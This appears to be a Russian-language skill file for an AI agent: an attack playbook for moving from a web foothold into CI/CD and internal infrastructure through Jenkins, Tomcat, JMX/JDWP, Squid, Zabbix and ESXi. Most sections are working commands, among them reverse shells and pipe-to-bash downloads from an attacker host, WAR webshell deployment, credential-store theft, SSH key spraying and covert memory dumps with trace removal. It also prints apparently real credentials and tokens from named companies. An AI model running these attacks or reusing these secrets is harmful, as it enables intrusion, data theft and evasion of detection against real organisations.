---
name: "jenkins-cicd-attack"
description: "Атака на CI/CD и внутреннюю инфраструктуру после web-foothold. Jenkins (открытый доступ / \"Allow anyone to do anything\" / Script Console Groovy RCE / credential store),"
---
# Jenkins / CI-CD атака + pivot во внутреннюю сеть

> Целевой паттерн: web-foothold → контейнер/хост → открытый proxy → Jenkins/Tomcat → центральный конфиг с секретами → БД → SSH по одному ключу. Разобран на реальном кейсе (Tez-tour, полная компрометация).

## Оглавление

1. [Обнаружение Jenkins и CI/CD](#1-обнаружение-jenkins-и-cicd)
2. [Jenkins Script Console → Groovy RCE](#2-jenkins-script-console--groovy-rce)
3. [Jenkins credential store → чужие секреты](#3-jenkins-credential-store--чужие-секреты)
4. [JMX без аутентификации → RCE](#4-jmx-без-аутентификации--rce)
5. [JDWP debugger → RCE](#5-jdwp-debugger--rce)
6. [Tomcat Manager → WAR-деплой](#6-tomcat-manager--war-деплой)
7. [Открытый HTTP-proxy (Squid) → pivot](#7-открытый-http-proxy-squid--pivot)
8. [Центральный конфиг с секретами](#8-центральный-конфиг-с-секретами)
9. [SVN/GitLab → история исходников](#9-svngitlab--история-исходников)
10. [SSH-ключ деплоя → N хостов](#10-ssh-ключ-деплоя--n-хостов)
11. [Кейс: Tez-tour kill chain](#11-кейс-tez-tour-kill-chain)
12. [Zabbix api_jsonrpc.php → RCE](#12-zabbix-api_jsonrpcphp--rce)
13. [vCenter/ESXi snapshot → дамп памяти](#13-vcenteresxi-snapshot--дамп-памяти)

---

## 1. Обнаружение Jenkins и CI/CD

```
# Признаки Jenkins
X-Jenkins / X-Hudson заголовки
/jenkins/, /ci/, /build/, /deploy/ в путях
X-Application-Context: jenkins (Tomcat)
Title: "Dashboard [Jenkins]"

# Быстрая проверка открытого Jenkins (без логина)
curl -s http://TARGET/jenkins/script | head
curl -s "http://TARGET/jenkins/api/json"          # API без авторизации
curl -s "http://TARGET/jenkins/computer/api/json" # список агентов
```

Ключевые точки входа без авторизации:
- `/script` — Script Console (Groovy RCE, если включён доступ)
- `/api/json`, `/computer/api/json`, `/credentials/store/system/domain/_/api/json` — данные
- Настройка **"Allow anyone to do anything"** (Authorization → Matrix) — это дефолт-ловушка: в документации помечена «только для разработки», но на проде живёт годами.

Проверка анонимного доступа:
```
curl -s "http://TARGET/jenkins/api/json?tree=jobs[name]"      # список job без логина
curl -s "http://TARGET/jenkins/scriptText" -d "script=println('x')"  # если 200 → RCE
```

---

## 2. Jenkins Script Console → Groovy RCE

Script Console (`/script` или `/manage` → Script Console) выполняет Groovy на master-ноде с правами Jenkins-процесса.

```groovy
// Кто мы
println(["bash","-c","id"].execute().text)
println(["bash","-c","hostname"].execute().text)

// Чтение файла
println(["bash","-c","cat /etc/apps/common.conf"].execute().text)
println(new File("/etc/passwd").text)

// Reverse shell (одной строкой)
r = ["bash","-c","bash -i >& /dev/tcp/ATTACKER/4444 0>&1"].execute()

// Через curl одним вызовом
println(["bash","-c","curl http://ATTACKER/shell.sh | bash"].execute().text)
```

Без GUI (через HTTP):
```bash
curl -s -X POST "http://TARGET/jenkins/scriptText" \
  --data-urlencode "script=println(['bash','-c','id'].execute().text)"
```

Обход при запрете scriptText: `manage/script`, Groovy через job-конфиг (Pipeline → "Pipeline script"), либо через `/script` с CSRF-токеном (crumb):
```bash
CRUMB=$(curl -s "http://TARGET/jenkins/crumbIssuer/api/json" | jq -r .crumb)
curl -s -X POST "http://TARGET/jenkins/script" -H "Jenkins-Crumb: $CRUMB" \
  --data-urlencode "script=println(['bash','-c','id'].execute().text)"
```

Дальше с правами Jenkins: читай конфиги, вытаскивай credential store, ищи SSH-ключи деплоя.

---

## 3. Jenkins credential store → чужие секреты

```bash
# Список credentials (нужен доступ, но при открытом Jenkins часто доступно)
curl -s "http://TARGET/jenkins/credentials/store/system/domain/_/api/json" | jq .

# Из Groovy вытащить секреты
# (master.key + hudson.util.Secret.decrypt)
println(new File("/var/lib/jenkins/secrets/master.key").text)
println(new File("/var/lib/jenkins/secrets/hudson.util.Secret").text)
```

Credential store в Jenkins — классическое место для: SVN/GitLab токенов, SSH private key деплоя, паролей от прод-серверов. В кейсе Tez-tour оттуда взяли `jenkins:FTR7E4sP` (SVN) и токен GitLab `hTMh88vRvspuzJvmrgBF`.

Также смотри `~/.ssh/`, `~/.subversion/`, `~/.git-credentials`, `~/.m2/settings.xml`, `~/.aws/credentials` на Jenkins-пользователе.

---

## 4. JMX без аутентификации → RCE

Tomcat/JVM, запущенные с флагом:
```
-Dcom.sun.management.jmxremote.authenticate=false
-Dcom.sun.management.jmxremote.port=8110
-Dcom.sun.management.jmxremote.ssl=false
```
дают RMI-based JMX без пароля.

```bash
# Проверка порта (RMI registry)
nmap -sV -p 8110 TARGET

# jconsole (GUI) → подключиться без креда → MBeans
# jmxterm — консольная эксплуатация
java -jar jmxterm.jar -l TARGET:8110
# в jmxterm:
#   beans   — список MBeans
#   get -d java.lang:type=Runtime -a -b SystemProperties
```

RCE через JMX (загрузка произвольного класса через MBean):
```bash
# mjet (MOGWAI Labs) — JMX exploitation toolkit
git clone https://github.com/mogwailabs/mjet
python3 mjet.py --jmxrole --jmxpassword '' TARGET 8110 \
  --deploy shell.jar --execute 'id'
# либо готовый эксплоит: ysoserial + jmx
```
Альтернативно: `java -jar ysoserial.jar ... | nc TARGET 8110` в связке с RMI-обёрткой (см. mjet/beanshooter). Инструмент `beanshooter` (qtc-de) тоже работает с JMX/JMXMP.

Признак: порты 8100-8699 (Jenkins/Tomcat) часто отдают и JMX (8110/8210/...) и JDWP (8109/8209/...).

---

## 5. JDWP debugger → RCE

Java Debug Wire Protocol, запущен с:
```
-agentlib:jdwp=transport=dt_socket,server=y,suspend=n,address=8109
```
Любой, кто знает порт, может подключиться отладчиком и выполнить код в JVM.

```bash
# Проверка порта
nmap -sV -p 8109 TARGET   # JDWP

# jdb (из JDK) — ручное подключение
jdb -attach TARGET:8109
# в jdb: threads, classes, eval new java.lang.String("x")

# jdwp-shellifier — авто RCE
python3 jdwp-shellifier.py -t TARGET -p 8109 --break-on java.lang.String.indexOf --cmd 'id'
```

В кейсе Tez-tour: 6 Tomcat-инстансов, порты 8109/8209/8309/8409/8509/8609 — все с JDWP. Это третий независимый вектор RCE на том же сервере (помимо Jenkins и JMX).

---

## 6. Tomcat Manager → WAR-деплой

`/manager/html` с дефолтными/слитыми кредами (`Deployer:Mix4Ww01d` в кейсе) = полный RCE через загрузку WAR.

```bash
# Проверка
curl -s -u Deployer:Pass "http://TARGET:8100/manager/text/list"

# Генерация WAR с шеллом
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f war -o shell.war

# Деплой через text API
curl -s -u Deployer:Pass --upload-file shell.war \
  "http://TARGET:8100/manager/text/deploy?path=/shell"
curl -s "http://TARGET:8100/shell/"   # триггер шелла

# Список приложений по инстансам (порты 8100-8600)
for p in 8100 8200 8300 8400 8500 8600; do
  curl -s -u Deployer:Pass "http://TARGET:$p/manager/text/list"
done
```

Порты Tomcat-инстансов в типовой раскладке: 8100 (portal/UserAdmin), 8200 (booking/armmanager), 8300 (user mgmt), 8400 (tariff/search), 8500 (whereToBuy/mini-sites), 8600 (nemo-robot).

---

## 7. Открытый HTTP-proxy (Squid) → pivot

Из Docker-контейнера (172.17.0.0/16) часто виден Squid на 3128, который принимает запросы без аутентификации и проксирует во всю внутреннюю сеть.

```bash
# Проверка открытого proxy
curl -x http://10.7.74.110:3128 http://INTERNAL_HOST/ -I
# HTTP 200 без 407 = proxy открыт

# Через proxy во внутренние сервисы
curl -x http://PROXY:3128 "http://xml.internal/api/v1/tours?limit=2"
curl -x http://PROXY:3128 http://jenkins.internal/ -I

# Внутренняя карта сети из /etc/hosts и DNS (после foothold)
cat /etc/hosts
cat /etc/resolv.conf
ip addr              # Docker → мы в контейнере 172.17.0.x
```

Почему работает: Docker-подсеть маршрутизируется через хост в сегмент 10.x; Squid с `http_access allow localnet` (слишком широкий localnet или `all`) не фильтрует источник. Это стандартный «мост» из контейнера в инфраструктурный сегмент (CI/CD, репозитории, БД).

Дальше через proxy доступно всё: Jenkins, SVN, GitLab, LDAP, XML-API без авторизации, Tomcat, Zabbix.

---

## 8. Центральный конфиг с секретами

Анти-паттерн крупных компаний: единый конфиг `globalProperties` → `/etc/apps/common.conf`, который читают ВСЕ Tomcat-инстансы, с паролями в открытом виде.

```bash
# Найти конфиг
grep -r "globalProperties\|common.conf" /etc/apps/ /opt/ 2>/dev/null
cat /etc/apps/common.conf

# Что искать (всё в одном файле)
grep -iE "password|pass|pwd|secret|key|token|jdbc|user" /etc/apps/common.conf
```

В кейсе Tez-tour один файл содержал: 3 Oracle-базы (пароли), 15 платёжных систем (Sberbank/Tinkoff/LiqPay/YooKassa/CloudPayments/...), JWT signing secret (108 символов), RabbitMQ, SMS-шлюзы, Tomcat Manager, страховые API, rsync secrets.

Вывод для отчёта: шифрование значений отсутствует, права на чтение не ограничены (читает любой процесс от имени `tez`). Централизация удобна для деплоя, но создаёт single point of failure — один файл = доступ ко всему.

Попутно смотреть:
```bash
cat /etc/rsyncd.secrets     # модули rsync (xmlgate, book, www...)
cat ~/.ssh/id_rsa*          # ключи деплоя
cat ~/.subversion/auth/svn.simple   # SVN-креды (часто plaintext)
```

---

## 9. SVN/GitLab → история исходников

```bash
# SVN list по репозиторию (креды из Jenkins credential store)
svn list --username jenkins --password FTR7E4sP \
  http://svn.internal/ --non-interactive

# Выкачать историю
svn log --username jenkins --password FTR7E4sP http://svn.internal/payment | head
svn checkout --username jenkins --password FTR7E4sP http://svn.internal/payment

# GitLab по токену
curl -s -H "PRIVATE-TOKEN: hTMh88vRvspuzJvmrgBF" "http://gitlab.internal/api/v4/projects"
```

В кейсе: SVN 113 репозиториев / 101 566 ревизий / история с 2010 года. В `payment` — интеграции со всеми банками (ключи полнее, чем в common.conf), в `authentication` — логика сессий и хэширования (вернее, его отсутствия), в `online/config/dataSource.xml` — строка подключения к dev-базе.

GitLab: токен принят, но у аккаунта expired пароль — фиксируем факт, токен отозвать.

---

## 10. SSH-ключ деплоя → N хостов

```bash
# Нашли RSA key без passphrase на Jenkins-пользователе
ls -la ~/.ssh/
cat ~/.ssh/known_hosts      # список хостов, куда ходил деплой
cat ~/.ssh/config           # часто StrictHostKeyChecking no

# Пробуем на все хосты
for h in $(awk '{print $1}' ~/.ssh/known_hosts); do
  ssh -i ~/.ssh/id_rsa -o StrictHostKeyChecking=no -o BatchMode=yes tez@$h 'id' 2>/dev/null && echo "OK $h"
done
```

В кейсе: один RSA-ключ (887 байт, RSA 2048, без passphrase) открывал shell на 46 серверах. `StrictHostKeyChecking no` прописали сами разработчики. На вторичном конфиг-сервере (zeus) — ещё один common.conf с production-кредами Tinkoff/Sberbank (полнее основного).

---

## 11. Кейс: Tez-tour kill chain

Полная цепочка (реальный разбор):

```
1. subfinder + crt.sh + alterx → upload.tez-tour.com (Uber-Uploader)
2. File upload bypass: .pht не в disallow-списке,
   nginx не блокирует .pht (знает только .php), Apache обрабатывает как PHP
   → webshell .pht → RCE от www-data (Docker 172.17.0.4)
3. На хосте уже чужой бэкдор ubr_data.php (cookie-based eval) — хост был
   скомпрометирован третьей стороной ДО теста
4. /etc/hosts → карта внутренней сети (10.7.74.x инфраструктура, 10.7.80.x прод)
5. Squid 3.1.23 (2014) на 10.7.74.110:3128 без auth → pivot на всю сеть
6. xml.tez-tour.com — XML API без авторизации (247K туров)
7. Jenkins "Allow anyone to do anything" → Script Console → RCE от tez@don
8. /etc/apps/common.conf → все пароли (3 Oracle, 15 платёжек, JWT secret...)
9. Oracle TEZREL: 73 схемы, 252M транзакций, 45.4M туристов, 182K паролей
   открытым текстом (armmanager:G3b6LK6uE98QnGjn)
10. SVN 113 репо (jenkins:FTR7E4sP) + Tomcat Manager 6 инстансов
    (Deployer:Mix4Ww01d) + SSH 46 хостов по одному ключу
11. LDAP anonymous bind (817 аккаунтов) + Zabbix guest + RabbitMQ прод-очереди
```

См. подробный разбор по Oracle → скилл `oracle-pentesting`, по upload-обходу → `web-rce-cookbook` (раздел File Upload).

**Главные выводы по цепочке:**
- CI/CD без авторизации (Jenkins/Tomcat/JMX/JDWP) = 4 независимых RCE на одном сервере.
- Центральный plaintext-конфиг = single point of failure для всех секретов компании.
- Один SSH-ключ деплоя без passphrase = доступ к 46 хостам.
- Открытый внутренний proxy (Squid) = мост из любого контейнера во всю сеть.

---

## 12. Zabbix (api_jsonrpc.php) → RCE

Мониторинг = готовый RCE, если есть креды админа (или guest с правом на scripts). Zabbix API —
один JSON-RPC эндпоинт `api_jsonrpc.php`, авторизация — токен сессии из `user.login`.

```bash
# 1) login → session token
curl -s -X POST https://zabbix.example/api_jsonrpc.php -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"user.login","params":{"username":"Admin","password":"Ask020713!"},"id":1}'
# → {"result":"<zbxtoken>"}

# 2) создать скрипт (type=0 shell, execute_on=1 = server)
curl -s -X POST https://zabbix.example/api_jsonrpc.php -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"script.create","params":{"name":"probe","type":0,"execute_on":1,"command":"id"},"id":2}'

# 3) исполнить на хосте (hostid из host.get)
curl -s -X POST https://zabbix.example/api_jsonrpc.php -H 'Content-Type: application/json-rpc' \
  -d '{"jsonrpc":"2.0","method":"script.execute","params":{"scriptid":"<id>","hostid":"10084"},"id":3}'
# → uid=1997(zabbix) — код исполняется на Zabbix-сервере/агенте
```

- Ключевые методы: `user.login`, `host.get`, `script.get`, `script.create`, `script.execute`.
- `execute_on`: 0 — agent, 1 — server. Значение `1` даёт код на самом Zabbix-сервере (как в кейсе Dodo).
- Без admin всё равно проверь: `Admin/zabbix` (дефолт), `guest` (часто разрешён просмотр), роль с правом
  Write на scripts, и `script.execute` от ограниченной роли.
- Из RCE на Zabbix-сервере дальше — по SSH-ключам/паролям на подключённые хосты (см. §10).
- Пароль Zabbix-админа часто совпадает с SSH/гипервизором (Dodo: `Ask020713!` на Zabbix+SSH+vCenter+ESXi).
- Глубже про Grafana→Zabbix (подделка admin-сессии через INSERT в `sessions` + HMAC `session_key`, `ZBXD system.run`) — см. скилл `monitoring-stack-rce`.

---

## 13. vCenter/ESXi snapshot → дамп памяти (креды/TOTP без файлов)

Креды, которых нет ни в одном конфиге, лежат в памяти работающей VM. Дамп через snapshot с флагом
памяти — следов почти нет (снапшот потом удаляется).

```bash
# ESXi shell (SSH root на хосте) или vCenter → vim-cmd
vim-cmd vmsvc/getallvms                       # список vmid
vim-cmd vmsvc/snapshot.create 155 probe 0 1   # последний флаг 1 = захват RAM

# скачать .vmem (лежит в datastore VM: /vmfs/volumes/<ds>/<vm>/probe-Snapshot1.vmem)
grep -a -iE "password|passwd|totp|secret|token|login" probe-Snapshot1.vmem

# после извлечения — удалить снапшот, чтобы не оставить следов
vim-cmd vmsvc/snapshot.remove 155 1
```

- Из `.vmem` вытаскиваются: пароли в process memory, TOTP-сиды (seed в памяти приложения-аутентификатора),
  ключи, токены сессий. Кейс Dodo: из 2 ГБ `.vmem` — `dodotool / nNnJ57sT6v` + TOTP-сид.
- `.vmem` — raw дамп RAM; `grep -a` по строкам работает, для полного анализа — Volatility/strings.
- Через vCenter UI/API то же самое: создать снапшот с памятью → выкачать `.vmem` из datastore.
- Целевая VM — «держатель секретов»: IdP, BI, data-платформа, платёжка, jump-хост.
- MFA не спасает: сид TOTP в памяти → генерируешь коды сам (см. `databricks-pentesting` §7).
